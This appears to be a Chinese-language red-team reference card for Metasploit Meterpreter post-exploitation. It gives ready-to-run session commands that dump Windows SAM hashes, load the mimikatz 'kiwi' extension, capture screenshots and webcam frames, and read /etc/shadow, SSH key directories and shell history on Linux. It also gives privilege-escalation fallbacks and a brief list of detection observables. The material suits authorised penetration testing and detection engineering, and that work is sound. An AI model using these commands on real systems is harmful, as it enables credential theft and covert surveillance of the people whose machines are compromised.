# Meterpreter 凭据与侦察命令（R-MSF-17）

- 服务：Meterpreter 会话（Windows/Linux 目标） ｜ 端口：— ｜ 动作：导出本地凭据与侦察信息（hashdump、kiwi、截屏、摄像头、读系统凭据文件） ｜ 工具：`msfconsole`（`sessions`、`hashdump`、`kiwi`、`screenshot`、`webcam_snap`） ｜ 适用系统与版本：Metasploit Framework 6.5.x（核对版本 6.5.7-dev）；Windows 目标用于 `hashdump`/`kiwi`/`screenshot`/`webcam_snap`，Linux 目标用于系统凭据文件读取 ｜ 前提：已取得 Meterpreter 会话，权限越高可获取的凭据越敏感 ｜ 占位符：`<SESSION_ID>` ｜ 证据状态：文档核对

## Windows 专属命令

`sessions -i <SESSION_ID> -C "hashdump"`
条件：Windows 目标的 Meterpreter 会话，通常需 SYSTEM 权限；权限不足会失败，可先 `getsystem` 或迁移到 SYSTEM 进程。
作用：`hashdump` 导出本地账户 SAM 哈希；写入目标与本地 loot 时记录时间。
`sessions -i <SESSION_ID> -C "load kiwi"`
条件：Windows 目标且已把对应扩展放进目标环境；高敏感操作在 EDR/AV 上容易被拦截，观察返回判断是否得手。
作用：`load kiwi` 把 mimikatz 扩展加载进当前 Meterpreter 会话，供后续凭据命令使用。
`sessions -i <SESSION_ID> -C "screenshot"`
条件：Windows 目标且会话有桌面访问权限时使用。
作用：`screenshot` 截取目标当前桌面画面并保存到 loot，用于确认交互环境。
`sessions -i <SESSION_ID> -C "webcam_snap"`
条件：目标存在摄像头设备且会话权限允许时使用。
作用：`webcam_snap` 抓取一帧摄像头画面保存到 loot。

## Linux 上对应的凭据位置

`sessions -i <SESSION_ID> -C "cat /etc/shadow"`
条件：Linux 目标；`/etc/shadow` 通常只有 root 可读，权限不足时返回拒绝。
作用：读取口令哈希文件；采集内容进入 loot 时按敏感材料保存，不要提交到仓库。
`sessions -i <SESSION_ID> -C "ls -l ~/.ssh"`
条件：Linux 目标，需目标用户的读权限；用于确认私钥/公钥文件与权限。
作用：`ls -l` 列出目标用户 SSH 目录，发现可用的私钥材料。
`sessions -i <SESSION_ID> -C "cat ~/.bash_history"`
条件：Linux 目标，需目标用户的读权限；历史文件可能为空或已被清理。
作用：读取 shell 历史，寻找口令、连接过的地址与运维习惯。

## 预期输出与失败分支

- 采集成功：命令回显哈希、扩展加载信息或保存路径，文件落入攻击方 `~/.msf4/loot/`。
- `Access denied` 一类：权限不足，先 `getuid` 确认并走提权路径。
- `load kiwi` 后无效果：非 Windows 或扩展缺失，转用系统文件读取。
- Linux 侧 `/etc/shadow`、`~/.ssh/` 与配置文件（如 `~/.aws/credentials`）是常规凭据来源；`~/.bash_history` 可能为空。
- 命令形态依据 Metasploit 文档，未对 `hashdump`/`kiwi`/`screenshot`/`webcam_snap` 做靶场实测。

## 对应检测观测

- SAM 访问（Windows `reg save` 类痕迹）、`lsass` 读取、屏幕/摄像头访问；Linux 侧 `/etc/shadow` 读取与 SSH 私钥读取。
- 检测映射参考 [终端检测机制深挖](../../../检测响应/终端检测机制深挖/README.md) 与本库相关 Sigma/YARA 说明。

## 来源与许可

- 命令名称与说明摘自 Metasploit Framework 文档（BSD）；未做靶场实测。
